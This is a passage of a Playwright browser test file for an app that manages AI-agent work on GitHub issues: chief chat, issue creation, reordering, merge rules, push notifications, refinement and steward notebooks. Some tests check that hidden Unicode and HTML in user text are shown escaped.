  await card("Goes on too").getByText("What the chief has prepared for it does not fit any more.").waitFor({ timeout: 5_000 });
  await card("Waits with a note").getByText("What the chief has prepared for it does not fit any more.").waitFor({ timeout: 5_000 });
  assert.equal(await newest().getByRole("button").count(), 0);

  // Of an older answer GitHub is asked for an issue only when the owner wants to read it.
  await tell({ issue: { number: 25, title: "Eleventh", body: "Even more." } });
  offers.length = 1;
  offers[0]!.args.number = 25;
  await prepare("And this one?");
  await button("Start this").waitFor({ timeout: 5_000 });
  await ask("Nothing else.");
  await tell({ chief: { done: "Fine." } });
  await has("Fine.");
  const older = page.locator("article.turn").nth(1);
  await page.reload();
  await older.getByRole("button", { name: "Show the issue" }).waitFor({ timeout: 5_000 });
  assert.equal(await page.getByText("Even more.").count(), 0);
  await older.getByRole("button", { name: "Show the issue" }).click();
  await older.getByText("Even more.").waitFor({ timeout: 5_000 });
  await older.getByRole("button", { name: "Start this" }).waitFor({ timeout: 5_000 });
  await toHome();
  await same();
});

test("a request in the chat becomes one issue and one delivery, whichever answer gets lost", async () => {
  const button = (name: string) => newest().getByRole("button", { name, exact: true });
  const prepare = async (question: string, title: string, text: string, tap = "Open it and start it") => {
    await ask(question);
    await tell({ chief: { done: "Read it and tap.", calls: [{ name: "offer_issue", args: { project: "web", title, text } }] } });
    await button(tap).waitFor({ timeout: 5_000 });
  };
  /** The numbers of the issues at GitHub with this title. */
  const issues = (title: string) =>
    page.evaluate(async (title) => ((await (await fetch("/v1/issues")).json()) as IssueList).projects[0]!.issues.filter((i) => i.title === title).map((i) => i.number), title);
  const started = async (title: string) => {
    await newest().getByText("This issue has a delivery now.").waitFor({ timeout: 5_000 });
    await newest().getByRole("link", { name: title, exact: true }).waitFor({ timeout: 5_000 });
    assert.equal(await newest().getByRole("button").count(), 0);
    const numbers = await issues(title);
    assert.equal(numbers.length, 1, title);
    stored.set(numbers[0]!, { title, state: "admitted" });
  };
  const long = Array.from({ length: 6 }, (_, i) => `- Line ${i + 1} of what must be true, with enough words that a phone needs two lines for it.`).join("\n");

  // The owner can read all of it without scrolling inside of it, and change it. The answer of the Hub gets lost.
  await toChief();
  await prepare("The menu has to close on a tap.", "Close the menu", `It stays open.\n\n${long}`);
  const text = newest().getByLabel("Text.");
  assert.equal(await text.inputValue(), `It stays open.\n\n${long}`);
  const devtools = await page.context().newCDPSession(page);
  await devtools.send("Emulation.setTouchEmulationEnabled", { enabled: true, maxTouchPoints: 5 });
  await fits("the card of a new issue");
  assert.ok(await text.evaluate((t) => t.scrollHeight <= t.clientHeight), "a part of the text is hidden");
  await devtools.send("Emulation.setTouchEmulationEnabled", { enabled: false });
  await devtools.detach();
  assert.deepEqual(await issues("Close the menu"), []);
  await newest().getByLabel("Title").fill(" ");
  assert.ok(await button("Open it and start it").isDisabled());
  await newest().getByLabel("Title").fill("Close the menu on a tap");
  await text.fill("It stays \u202eopen\u200b.");
  assert.equal(await text.inputValue(), "It stays \\u202eopen\\u200b.", "what the owner pastes can hide something");
  await newest().getByLabel("Title").fill("Close the menu\u2066");
  assert.equal(await newest().getByLabel("Title").inputValue(), "Close the menu\\u2066");
  await newest().getByLabel("Title").fill("Close the menu on a tap");
  await text.fill("It stays open.");
  const sent = JSON.parse(await losing("**/v1/issues/web", () => button("Open it and start it").click()));
  assert.deepEqual([sent.title, sent.text, sent.repo], ["Close the menu on a tap", "It stays open.", "acme/web"]);
  await started("Close the menu on a tap");

  // The answer of GitHub to the Hub gets lost.
  await prepare("And it needs a shadow.", "Give the menu a shadow", "It has none.");
  await tell({ lose: true });
  await button("Open it and start it").click();
  await newest().getByText("The Hub has not answered yet.").waitFor({ timeout: 5_000 });
  await page.clock.runFor(6_000);
  await started("Give the menu a shadow");

  // Nobody knows whether it was opened. The card says so, and where to look.
  await page.route("**/v1/chief", async (route) => {
    const response = await route.fetch();
    const json = (await response.json()) as Chief;
    Object.assign(json.turns[0]!.offers?.[0] ?? {}, { unsure: true });
    await route.fulfill({ response, json });
  });
  await prepare("And a title.", "Give the menu a title", "It has none.", "Open it again and start it");
  await newest().getByText("Nobody knows whether GitHub has opened this issue already.").waitFor({ timeout: 5_000 });
  await page.unroute("**/v1/chief");

  // The issue was opened and did not start, and the project has another repository since, with an issue of this number.
  await tell({ issue: { number: 26, title: "Of the other repository", body: "Not this one." } });
  await page.route("**/v1/chief", async (route) => {
    const response = await route.fetch();
    const json = (await response.json()) as Chief;
    Object.assign(json.turns[0]!.offers![0]!, { number: 26, repo: "acme/old", open: false });
    await route.fulfill({ response, json });
  });
  await page.reload();
  await newest().getByText("The project has another repository now").waitFor({ timeout: 5_000 });
  await newest().getByRole("link", { name: "acme/old#26" }).waitFor({ timeout: 5_000 });
  assert.equal(await newest().getByRole("button").count(), 0);
  // The other repository has no issue with this number. The one that the owner has opened is there all the same.
  await page.unroute("**/v1/chief");
  await page.route("**/v1/chief", async (route) => {
    const response = await route.fetch();
    const json = (await response.json()) as Chief;
    Object.assign(json.turns[0]!.offers![0]!, { number: 404, repo: "acme/old", open: false });
    await route.fulfill({ response, json });
  });
  await page.reload();
  await newest().getByText("or the project has another repository since").waitFor({ timeout: 5_000 });
  await newest().getByRole("link", { name: "acme/old#404" }).waitFor({ timeout: 5_000 });
  await page.unroute("**/v1/chief");
  await toHome();
  await same();
});

test("the owner sees an order that the chief made, and puts the old one back", async () => {
  const order = () => page.locator("section", { hasText: "Moving" }).locator("h3").allInnerTexts();
  const before = await order();
  const issues = await page.locator("section", { hasText: "Moving" }).locator(".top a:first-of-type").allInnerTexts();
  assert.ok(before.length >= 3, before.join());
  const last = [2, 1].map((i) => `#${issues[i]!.split("#")[1]}`);
  const wanted = [before[2], before[1], before[0], ...before.slice(3)];
  const reorder = async (question: string) => {
    await toChief();
    await ask(question);
    await tell({ chief: { done: "They come first now.", calls: [{ name: "order", args: { deliveries: last } }] } });
    await has("They come first now.");
  };
  const notice = page.locator(".order");
  const named = () => notice.first().locator("li").allInnerTexts();

  // In the chat. The first answer to the button gets lost.
  await reorder("Put these first.");
  await newest().getByText("The chief changed the order of the work, now. It put these first:").waitFor({ timeout: 5_000 });
  const names = await named();
  assert.ok(names.length === 2 && names[0]!.endsWith(before[2]!) && names[1]!.endsWith(before[1]!), names.join());
  await toHome();
  assert.deepEqual(await order(), wanted);
  assert.deepEqual(await named(), names);
  await toChief();
  await losing("**/old-order", () => notice.first().getByRole("button", { name: "Put the old order back" }).click());
  await newest().getByText("The old order is back, now.").waitFor({ timeout: 5_000 });
  assert.equal(await notice.first().getByRole("button").count(), 0);
  await toHome();
  assert.deepEqual(await order(), before);
  assert.equal(await notice.count(), 0);

  // On the home page.
  await reorder("Once more.");
  await toHome();
  assert.deepEqual(await order(), wanted);
  await notice.getByRole("button", { name: "Put the old order back" }).click();
  await notice.waitFor({ state: "detached", timeout: 5_000 });
  assert.deepEqual(await order(), before);
  await same();
});

test("the chief at the limit of the plan", async () => {
  await toChief();
  await ask("What next?");
  await tell({ chief: { fail: "429", used: true } });
  await has("The plan of Claude Code has reached its limit.");
  await shows("Try again in 2 h");
  await ask("Still?");
  await has("The plan of Claude Code has reached its limit.");
  await tell({ chief: { runner: false } });
  await toHome();
  await same();
});

test("each page fits a phone, and the focus goes with it", async () => {
  const long = `Keep the order of the deliveries ${"when_the_Hub_starts_again_".repeat(6)}`;
  await deliver(14, long, "needs_owner", `The reviewer and the coder do not agree.\n\n${"internal/hub/store/".repeat(10)}`);
  await tell({ issue: { number: 22, title: long, body: `  ${"x".repeat(300)}` } });
  const devtools = await page.context().newCDPSession(page);
  await devtools.send("Emulation.setTouchEmulationEnabled", { enabled: true, maxTouchPoints: 5 });
  await shows("The reviewer and the coder do not agree.");
  await fits("home");

  await page.getByRole("link", { name: long }).click();
  await focused("h1", "Keep the order");
  await page.getByRole("button", { name: "Cancel this delivery" }).click();
  await fits("a delivery that has stopped");
  await page.goBack();
  await focused("h1", "Constellation");
  await page.getByRole("link", { name: "Third" }).click();
  await page.locator(".steps summary", { hasText: "Code" }).first().click();
  await page.locator(".tool").nth(1).waitFor({ timeout: 5_000 });
  await fits("a transcript with 2 calls that are closed");
  await page.locator(".tool summary", { hasText: "error" }).click();
  await fits("a delivery with a transcript");
  await page.goBack();

  await page.getByRole("link", { name: "Ask the chief" }).click();
  await focused("h1", "Ask the chief");
  await fits("the chief");
  await page.goBack();

  await page.getByRole("link", { name: "Start an issue" }).click();
  await focused("h1", "Which issue should start?");
  await fits("the issues");
  await page.getByRole("link", { name: long }).click();
  await focused("h1", "Keep the order");
  await fits("an issue");
  await page.goto(`${url}/#rules`);
  await focused("h1", "What may the Hub merge by itself?");
  await page.getByRole("button", { name: "Let it merge L4" }).click();
  await fits("the merge rules");
  await page.goto(`${url}/#delivery/01M9Z5WDFDYFVJEA317RDF5AG3`);
  await focused("h1", "The Hub does not have this delivery");
  await fits("no delivery");
  // The page is clear of the edges of the phone.
  assert.match((await page.locator("meta[name=viewport]").getAttribute("content"))!, /viewport-fit=cover/);
  await devtools.send("Emulation.setSafeAreaInsetsOverride", { insets: { top: 59, right: 20, bottom: 34, left: 20 } });
  assert.deepEqual(await page.getByRole("link", { name: "All deliveries" }).boundingBox().then((b) => [b!.x, b!.y]), [20, 59]);
  await page.getByRole("link", { name: "All deliveries" }).click();
  await focused("h1", "Constellation");

  // The bar for a lost connection is over the page, so it moves nothing under a finger.
  await page.getByRole("button", { name: "Tell me when a delivery needs me" }).waitFor({ timeout: 5_000 }); // the last thing that the page asks for
  const button = page.locator("section .button").first();
  const before = (await button.boundingBox())!;
  await tell({ stop: true });
  await page.clock.runFor(46_000);
  await shows("Not connected to the Hub");
  assert.deepEqual(await button.boundingBox(), before);
  const bar = (await page.locator(".bar").boundingBox())!;
  assert.deepEqual([bar.x, bar.width, bar.y + bar.height], [20, 375 - 40, 812 - 34]);
  await tell({ start: true });
  await page.clock.runFor(6_000);
  await page.getByText("Not connected to the Hub").waitFor({ state: "detached", timeout: 5_000 });
  assert.deepEqual(await button.boundingBox(), before);
  await devtools.detach(); // which ends what it has changed
  await same();
});

test("notifications", async () => {
  // The browser of a test has no push service, so it gets a subscription that looks like one.
  await page.context().grantPermissions(["notifications"], { origin: url });
  await page.evaluate(async () => {
    const { publicKey } = await crypto.subtle.generateKey({ name: "ECDH", namedCurve: "P-256" }, true, ["deriveBits"]);
    const text = (raw: ArrayBuffer) => btoa(String.fromCharCode(...new Uint8Array(raw))).replaceAll("+", "-").replaceAll("/", "_").replaceAll("=", "");
    const keys = { p256dh: text(await crypto.subtle.exportKey("raw", publicKey)), auth: text(new ArrayBuffer(16)) };
    let made: object | null = null;
    let last: object | null = null;
    let free = Promise.resolve();
    Object.assign(window, { subscribedAgain: () => (made = last), hold: () => void (free = new Promise((done) => Object.assign(window, { release: done }))) });
    PushManager.prototype.getSubscription = async () => made as PushSubscription | null;
    PushManager.prototype.subscribe = async (options) => {
      if (new Uint8Array(options!.applicationServerKey as ArrayBuffer).length !== 65) throw new Error("no key of the Hub");
      await free;
      last = made = { endpoint: "https://web.push.apple.com/x", toJSON: () => ({ keys }), unsubscribe: async () => ((made = null), true) };
      return made as PushSubscription;
    };
  });
  // A service worker that does not start leaves nothing hanging.
  const start = page.getByRole("button", { name: "Tell me when a delivery needs me" });
  await page.evaluate(() => Object.defineProperty(navigator.serviceWorker, "ready", { configurable: true, get: () => {
    document.title = "waiting";
    return new Promise(() => {});
  } }));
  await start.click();
  await page.waitForFunction(() => document.title === "waiting", undefined, { polling: 20 });
  await page.clock.runFor(31_000);
  await shows("The browser does not start what shows them.");
  await page.evaluate(() => Reflect.deleteProperty(navigator.serviceWorker, "ready"));

  // The Hub does it, and its answers get lost. Then the page offers to ask, not to turn them on.
  let lost = false;
  await page.route("**/v1/push", async (route) => {
    if (route.request().method() === "POST") {
      assert.equal((await route.fetch()).status(), 204);
      lost = true;
    }
    await (lost ? route.abort() : route.continue());
  });
  await start.click();
  await shows("The Hub does not say whether they are on.");
  assert.equal(await start.count(), 0);
  // An answer from before a change elsewhere does not stay: the page asks once more.
  await page.unroute("**/v1/push");
  let asked = 0;
  await page.route("**/v1/push", async (route) => {
    if (++asked > 1) return route.continue();
    await page.evaluate(() => window.dispatchEvent(new Event("online")));
    const { key } = (await (await route.fetch()).json()) as { key: string };
    await route.fulfill({ json: { key, endpoints: [] } });
  });
  await page.getByRole("button", { name: "Ask again" }).click();
  await shows("This browser tells you when a delivery is ready or has stopped.");
  assert.equal(asked, 2);
  await page.unroute("**/v1/push");

  // The Hub refuses here while another tab turns them on: the page says only what is true now.
  await page.route("**/v1/push", (route) => (route.request().method() === "DELETE" ? route.abort() : route.continue()));
  await page.getByRole("button", { name: "Turn off" }).click();
  await start.waitFor({ timeout: 5_000 });
  await page.unroute("**/v1/push");
  let refused = false;
  await page.route("**/v1/push", async (route) => {
    if (route.request().method() === "POST") {
      refused = true;
      return route.fulfill({ status: 502, body: "refused" });
    }
    if (refused) await page.evaluate(() => (window as unknown as { subscribedAgain(): void }).subscribedAgain());
    await route.continue();
  });
  await start.click();
  await shows("This browser tells you when a delivery is ready or has stopped.");
  assert.ok(refused);
  assert.equal(await page.getByText("refused").count(), 0);
  await page.unroute("**/v1/push");

  // The subscription of an earlier pairing can still bring some, so it is not shown as off.
  await page.route("**/v1/push", async (route) => {
    const { key } = (await (await route.fetch()).json()) as { key: string };
    await route.fulfill({ json: { key, endpoints: [] } });
  });
  await page.evaluate(() => window.dispatchEvent(new Event("online")));
  await shows("This browser may still get them from when it was paired before.");
  await page.unroute("**/v1/push");
  await page.evaluate(() => window.dispatchEvent(new Event("online")));
  await shows("This browser tells you when a delivery is ready or has stopped.");

  // What the Hub sends becomes a notification.
  const link = (await page.locator("section", { hasText: "Needs you" }).locator("h3 a").first().getAttribute("href"))!;
  const message = { title: "Ready: a\u202eb", body: "acme/web#13", to: link, tag: "13", count: 2 };
  const devtools = await page.context().newCDPSession(page);
  const registered = new Promise<string>((done) =>
    devtools.on("ServiceWorker.workerRegistrationUpdated", ({ registrations }) => registrations[0] && done(registrations[0].registrationId)));
  await devtools.send("ServiceWorker.enable");
  // Chromium forgets a notification when a page asks for the list while it is being shown. So the
  // worker says when it has been shown, and only then the page asks.
  const worker = page.context().serviceWorkers()[0]!;
  const shown = worker.evaluate(() => new Promise<void>((done, failed) => {
    const { registration } = self as unknown as { registration: ServiceWorkerRegistration };
    const show = registration.showNotification.bind(registration);
    registration.showNotification = async (...all) => void (await show(...all).then(done, failed));
  }));
  await worker.evaluate(() => {}); // the one above has begun
  await devtools.send("ServiceWorker.deliverPushMessage", { origin: url, registrationId: await registered, data: JSON.stringify(message) });
  await shown;
  const got = await page.evaluate(async () =>
    (await (await navigator.serviceWorker.ready).getNotifications()).map((n) => [n.title, n.body, n.tag, n.data as string]));
  assert.deepEqual(got, [["Ready: a\\u202eb", "acme/web#13", "13", link]]);

  // A click on it opens its delivery in the page that is there.
  await worker.evaluate(async () => {
    const worker = self as unknown as { registration: ServiceWorkerRegistration };
    const [notification] = await worker.registration.getNotifications();
    const click = new (self as unknown as { NotificationEvent: new (type: string, init: object) => Event }).NotificationEvent("notificationclick", { notification });
    self.dispatchEvent(click);
  });
  await page.waitForURL(`${url}/${link}`, { timeout: 5_000 });
  await page.goBack();
  await page.getByRole("button", { name: "Turn off" }).click();
  await start.waitFor({ timeout: 5_000 });

  // The owner looks at a delivery while they are being turned on.
  await page.evaluate(() => (window as unknown as { hold(): void }).hold());
  await start.click();
  await page.locator(`h3 a[href="${link}"]`).click();
  await page.waitForURL(`${url}/${link}`, { timeout: 5_000 });
  await page.goBack();
  await shows("Asking.");
  await page.evaluate(() => (window as unknown as { release(): void }).release());
  await shows("This browser tells you when a delivery is ready or has stopped.");
  await page.getByRole("button", { name: "Turn off" }).click();
  await start.waitFor({ timeout: 5_000 });
  await same();
});

test("the owner lets the Hub merge, and stops it", async () => {
  await page.goto(`${url}/#`);
  await page.getByRole("link", { name: "Merge rules" }).click();
  await focused("h1", "What may the Hub merge by itself?");
  await shows("The Hub merges nothing here.");
  /** What the Hub has stored. */
  const stored = () => page.evaluate(async () => ((await (await fetch("/v1/merge-rules")).json()) as MergeRules).branches.map((b) => `${b.repo} ${b.base} ${b.rule?.upTo} ${b.rule?.browser}`));

  // Not while the page does not know.
  await tell({ stop: true });
  await page.clock.runFor(46_000);
  await shows("Whether the Hub merges here is not known now.");
  assert.equal(await page.getByText("The Hub merges nothing here.").count(), 0);
  await tell({ start: true });
  await page.clock.runFor(6_000);
  await shows("The Hub merges nothing here.");

  // Nothing is on before the owner has said it twice.
  await page.getByRole("button", { name: "Let it merge L3 and L4" }).click();
  await focused("p", "From now on the Hub merges L3 and L4 into main of acme/web, and nobody reads the change before. Turn this on?");
  assert.deepEqual(await stored(), ["acme/web main undefined undefined"]);
  await page.getByRole("button", { name: "No", exact: true }).click();
  await focused("button", "Let it merge L4");
  await page.getByRole("button", { name: "Let it merge L3 and L4" }).click();
  await page.getByRole("button", { name: "Yes, turn it on" }).click();
  await shows("The Hub merges L3 and L4 into main without asking you.");
  await focused("section", "acme/web");
  assert.deepEqual(await stored(), ["acme/web main L3 test"]);

  // A delivery says what the rule did, and why one is the owner's after all.
  await deliver(31, "Tenth", "ready", "a decision on pull request 131. The Hub did not merge it: <b>bob</b> asked for changes");
  await tell({ try: { issue: 31, refused: "<b>bob</b> asked for changes" } });
  await page.goto(`${url}/#`);
  await shows("The Hub did not merge it: <b>bob</b> asked for changes");
  await page.getByRole("link", { name: "Tenth" }).click();
  await shows("the Hub asked GitHub to merge it now. It is yours: <b>bob</b> asked for changes");
  await deliver(31, "Tenth", "merged");

  // Only while the delivery waits for the merge is the Hub about to do it.
  await deliver(33, "Eleventh", "ready");
  await deliver(33, "Eleventh", "verifying");
  await tell({ try: { issue: 33, waits: true } });
  await page.goto(`${url}/#`);
  await page.getByRole("link", { name: "Eleventh" }).click();
  await shows("the Hub is about to merge it");
  await deliver(33, "Eleventh", "needs_owner");
  await shows("not merged by the Hub");
  assert.equal(await page.getByText("the Hub is about to merge it").count(), 0);
  await deliver(33, "Eleventh", "merged");

  // The answer gets lost, and the rule is off all the same.
  await page.goto(`${url}/#rules`);
  const sent: string[] = [];
  await page.route("**/v1/merge-rules", async (route) => {
    if (route.request().method() === "GET") return route.continue();
    sent.push(route.request().postData()!);
    if (sent.length === 2) return route.continue();
    await route.fetch();
    await route.abort();
  });
  await page.getByRole("button", { name: "Turn it off" }).click();
  await shows("The Hub has not answered yet.");
  assert.deepEqual(await stored(), ["acme/web main undefined undefined"]);
  await page.clock.runFor(5_500);
  await shows("The Hub merges nothing here.");
  await page.getByText("The Hub has not answered yet.").waitFor({ state: "detached", timeout: 5_000 });
  assert.deepEqual([sent.length, new Set(sent).size], [2, 1]);

  // The same when it is turned on: the page does not say that the Hub merges nothing.
  sent.length = 0;
  await page.getByRole("button", { name: "Let it merge L4" }).click();
  await page.getByRole("button", { name: "Yes, turn it on" }).click();
  await shows("The Hub has not answered yet.");
  await shows("Whether the Hub merges here is not known now.");
  assert.deepEqual(await stored(), ["acme/web main L4 test"]);
  await page.clock.runFor(5_500);
  await shows("The Hub merges L4 into main without asking you.");
  await page.unroute("**/v1/merge-rules");
  await page.getByRole("button", { name: "Turn it off" }).click();
  await shows("The Hub merges nothing here.");
  assert.deepEqual(await stored(), ["acme/web main undefined undefined"]);
  await page.goto(`${url}/#`);
  await shows("Start an issue");
  await same();
});

test("the owner refines an issue with an agent, and starts exactly what is on the screen", async () => {
  const button = (name: string) => page.getByRole("button", { name, exact: true });
  const issue = async (n: number) => page.evaluate(async (n) => (await (await fetch(`/v1/issues/web/${n}`)).json()) as { title: string; body: string }, n);
  await tell({ issue: { number: 30, title: "Menu", body: "Menu broken" } });
  await page.evaluate(() => void (location.hash = "issue/web/30"));
  await button("Refine this first").click();
  await shows("The agent works on it.");
  const devtools = await page.context().newCDPSession(page);
  await devtools.send("Emulation.setTouchEmulationEnabled", { enabled: true, maxTouchPoints: 5 });
  await fits("a refinement that works");
  await tell({ refine: { asks: "On a tap,\nor on Escape too?" } });
  await shows("or on Escape too?");
  assert.equal(await button("Send").isDisabled(), true);
  await page.evaluate(() => void (location.hash = ""));
  await page.getByRole("link", { name: "Menu", exact: true }).click();
  await page.getByLabel("Your answer").fill("On both.");
  await button("Send").click();
  await shows("The agent works on it.");
  await tell({ refine: { fail: "the model is away" } });
  await shows("This brought nothing: the model is away");
  await button("Try again").click();
  await shows("The agent works on it.");
  const text = "The menu closes on a tap outside of it and on Escape.\n\nDone when a test shows both.";
  await tell({ refine: { title: "Close the menu", text } });
  await shows("There is a draft for you to read.");
  const field = page.getByLabel("Text. The agent wrote it");
  assert.equal(await field.inputValue(), text);
  await shows("> Menu broken");
  await fits("a draft");
  if (process.env.SHOTS) await page.screenshot({ path: `${process.env.SHOTS}/refine.png`, fullPage: true });
  assert.deepEqual([(await issue(30)).title, await field.evaluate((e) => e.scrollHeight <= e.clientHeight + 2)], ["Menu", true]);

  await devtools.send("Emulation.setTouchEmulationEnabled", { enabled: false });

  // What the owner has written stays when the page is loaded again, and hides nothing.
  await field.fill(`${text} \u202eNot by itself.`);
  await page.reload();
  assert.equal(await field.inputValue(), `${text} \\u202eNot by itself.`);
  await field.fill(`${text} Not by itself.`);

  // The next draft has no words of the one before, and those of the owner stay to be read.
  await shows("The agent does not get what you changed in the draft.");
  await page.getByLabel("Or say what the agent should change").fill("Shorter.");
  await button("Send").click();
  await shows("The agent works on it.");
  await tell({ refine: { title: "Close the menu", text: "It closes on a tap and on Escape." } });
  await page.locator("summary", { hasText: "An earlier draft, as you changed it: Close the menu" }).click();
  await shows("Done when a test shows both. Not by itself.");
  assert.equal(await field.inputValue(), "It closes on a tap and on Escape.");

  // The answer of GitHub gets lost, and later that of the Hub is the one that counts.
  await tell({ lose: true });
  await button("Update and start").click();
  await shows("The Hub has not answered yet.");
  await page.clock.runFor(6_000);
  await shows("The issue has the new text.");
  await page.getByRole("link", { name: "Close the menu", exact: true }).waitFor({ timeout: 5_000 });
  assert.deepEqual([await button("Update and start").count(), await button("Stop refining").count()], [0, 0]);
  const now = await issue(30);
  assert.deepEqual([now.title, now.body], ["Close the menu", "It closes on a tap and on Escape.\n\n---\n\nWritten by bob before this was refined:\n\n> Menu broken"]);
  stored.set(30, { title: "Close the menu", state: "admitted" });

  // An issue that has another text meanwhile stays as it is. The owner can stop.
  await tell({ issue: { number: 36, title: "Guide", body: "Write one." } });
  await page.evaluate(() => void (location.hash = "issue/web/36"));
  await button("Refine this first").click();
  await shows("The agent works on it.");
  await tell({ refine: { title: "Write a guide", text: "How to install it." } });
  await shows("There is a draft for you to read.");
  await tell({ issue: { number: 36, title: "Guide", body: "Two of them." } });
  await button("Only update").click();
  await shows("so the Hub leaves it as it is");
  assert.equal((await issue(36)).body, "Two of them.");
  // Another browser starts it, so its text stays.
  await deliver(36, "Guide", "verifying");
  await shows("This issue has a delivery now, so its text stays as it is");
  assert.deepEqual([await button("Update and start").isDisabled(), await button("Only update").isDisabled()], [true, true]);
  await button("Stop refining").click();
  await button("Yes, stop it").click();
  await shows("The issue was left as it was.");
  await page.evaluate(() => void (location.hash = ""));
  await shows("Start an issue");
  assert.equal(await page.getByRole("heading", { name: "Refining" }).count(), 0);
  await same();
});

test("an issue stays in the repository where the owner read it", async () => {
  await page.unroute("**/start"); // no answer gets lost here
  await tell({ project: { name: "api", repo: "acme/api" } });
  await tell({ issue: { number: 22, title: "Eighth", body: "Please." } });
  await page.evaluate(() => void (location.hash = "issue/api/22"));
  const where = (repo: string) => page.getByRole("link", { name: `${repo}#22` });
  const start = page.getByRole("button", { name: "Start this" });
  await where("acme/api").waitFor({ timeout: 5_000 });
  await tell({ project: { name: "api", repo: "acme/other" } });
  await start.click();
  await shows("nothing started");
  await shows("The project has another repository since you opened this issue: acme/other.");
  assert.deepEqual([await where("acme/api").count(), await where("acme/other").count(), await start.isDisabled()], [1, 0, true]);
  await page.getByRole("button", { name: "Show the new text" }).click();
  await where("acme/other").waitFor({ timeout: 5_000 });
  assert.equal(await start.isDisabled(), false);
});

test("a project that the Hub cannot read hides no other", async () => {
  await tell({ project: { name: "old", repo: "acme/old", broken: true } });
  await page.evaluate(() => void (location.hash = "issues"));
  const old = page.locator("section", { hasText: "The Hub cannot read this project" });
  await old.getByRole("heading", { name: "old" }).waitFor({ timeout: 5_000 });
  assert.equal(await old.locator("li").count(), 0);
  assert.equal(await page.getByRole("link", { name: "Eighth" }).count(), 2);
});

test("a steward has a notebook, which only the owner writes", async () => {
  const devtools = await page.context().newCDPSession(page);
  await devtools.send("Emulation.setTouchEmulationEnabled", { enabled: true, maxTouchPoints: 5 });
  await tell({ project: { name: "plans", repo: "acme/private-plans" } });
  await page.goto(`${url}/#`);
  await page.getByRole("link", { name: "Stewards" }).click();
  await focused("h1", "Who looks after which repositories?");
  await shows("There is no steward yet.");
  await page.getByLabel("Its name").fill("apps");
  await page.getByRole("checkbox", { name: "plans" }).check();
  await page.getByRole("checkbox", { name: "web" }).check();
  await fits("a new steward");
  await page.getByRole("button", { name: "Make it" }).click();
  await shows("a steward is for public repositories or for private ones"); // from the Hub
  await page.getByRole("checkbox", { name: "plans" }).uncheck();
  await page.getByRole("button", { name: "Make it" }).click();
  await focused("h1", "apps");
  await shows("It is empty.");
  const stored = () => page.evaluate(async () => (await (await fetch("/v1/stewards/apps")).json()) as StewardPage);
  const ask = async (text: string, seen: number) => {
    const response = await fetch(`${url}/v1/taps`, { method: "POST", headers: { Authorization: `Bearer ${chief}`, "Content-Type": "application/json" }, body: JSON.stringify({ changeId: ulid(Date.now()), kind: "notebook", steward: "apps", text, seen }) });
    assert.equal(response.status, 200, await response.text());
  };

  // What the owner writes is there after a load of the page, with the version that it was made from.
  await page.getByRole("button", { name: "Change it" }).click();
  await focused("textarea", "");
  await page.locator("#notebook").fill("Small pull requests.\nNo new packages.");
  await page.reload();
  assert.equal(await page.locator("#notebook").inputValue(), "Small pull requests.\nNo new packages.");
  await fits("a notebook that the owner writes");
  await page.getByRole("button", { name: "Save it" }).click();
  await focused("h2", "Notebook");
  await shows("in the browser test.");
  assert.deepEqual((await stored()).steward.notebook.text, "Small pull requests.\nNo new packages.");

  // The chief asks for another text while the owner changes the notebook. Neither gets lost.
  await ask("Small pull requests.\n<b>Security</b> first.", 1);
  const card = page.getByRole("article", { name: "Notebook of apps" });
  await card.getByText("<b>Security</b> first.").waitFor({ timeout: 5_000 });
  await card.getByText("No new packages.").waitFor({ timeout: 5_000 });
  await fits("a steward with a card");
  await page.getByRole("button", { name: "Change it" }).click();
  await page.locator("#notebook").fill("Mine.");
  await card.getByRole("button", { name: "Save it" }).click();
  await shows("The notebook has been changed since you began");
  assert.equal((await stored()).steward.notebook.version, 2);
  const mine = page.locator("section", { has: page.locator("#notebook") }).getByRole("button", { name: "Save it" });
  assert.equal(await mine.isDisabled(), true);
  await page.getByRole("button", { name: "Keep mine in its place" }).click();
  await mine.click();
  await shows("Version 2");
  assert.deepEqual(await stored().then((p) => [p.steward.notebook.version, p.steward.notebook.text, p.older.map((n) => n.version)]), [3, "Mine.", [2, 1]]);

  // The home page has a card too.
  await ask("Later.", 3);
  await page.goto(`${url}/#`);
  await page.getByRole("article", { name: "Notebook of apps" }).getByText("Later.").waitFor({ timeout: 5_000 });
  await page.getByRole("link", { name: "apps", exact: true }).click();
  await card.getByRole("button", { name: "No", exact: true }).click();
  await card.waitFor({ state: "detached", timeout: 5_000 });
  assert.equal((await stored()).steward.notebook.text, "Mine.");
  await page.getByRole("button", { name: "Change it" }).click();
  await page.getByRole("button", { name: "Leave it as it was" }).click();
  await focused("h2", "Notebook");
  await page.getByRole("button", { name: "Change the group" }).click();
  await fits("a group that the owner changes");
  await page.getByRole("checkbox", { name: "web" }).uncheck();
  await page.getByRole("button", { name: "Save the group" }).click();
  await shows("It has no project.");
  await devtools.detach();
  await page.goto(`${url}/#`);
  await shows("Start an issue");
});

test("a look brings ideas, and one starts with exactly what is on the screen", async () => {
  const devtools = await page.context().newCDPSession(page);
  await devtools.send("Emulation.setTouchEmulationEnabled", { enabled: true, maxTouchPoints: 5 });
  await tell({ issue: { number: 41, title: "Faster lists", body: "The lists are slow." } });
  await page.goto(`${url}/#steward/apps`);
  await page.getByRole("button", { name: "Change the group" }).click();
  await page.getByRole("checkbox", { name: "web" }).check();
  await page.getByRole("button", { name: "Save the group" }).click();
  await page.getByRole("button", { name: "Look now" }).click();
  await page.getByRole("button", { name: "Stop looking" }).click();
  await shows("stopped by test");
  await page.getByRole("button", { name: "Look now" }).click();
  await shows("waits");
  const idea = (title: string, more = {}) => ({ title, body: `Do it: ${title}.`, why: "It costs a round each time.", evidence: [], benefit: "high", size: "S", weakness: false, ...more });
  await tell({ look: { kind: "look", lines: ["Its tests need Go 1.27.", "Lines <b>are</b> text."], gone: [], ideas: [
    idea("fix: the order", { evidence: [{ note: "It sorts twice.", path: "web/src/a b.ts", line: 3 }, { note: "The owner wrote of it.", number: 41 }, { note: "A word without a place." }] }),
    idea("docs: how to start", { size: "M" }),
    idea("fix: a hole", { benefit: "medium", weakness: true }),
    { issue: 41, why: "People wait.", evidence: [], benefit: "low", size: "L", weakness: false },
  ] } });
  await shows("4 new ideas");
  await page.locator(".steps summary", { hasText: "Agent" }).click();
  await shows("The agent starts");
  await fits("a steward with a look");

  // A line goes into the notebook only with a tap.
  const line = page.getByRole("article").filter({ hasText: "Its tests need Go 1.27." });
  await line.getByRole("button", { name: "Add it to the notebook" }).click();
  await line.waitFor({ state: "detached", timeout: 5_000 });
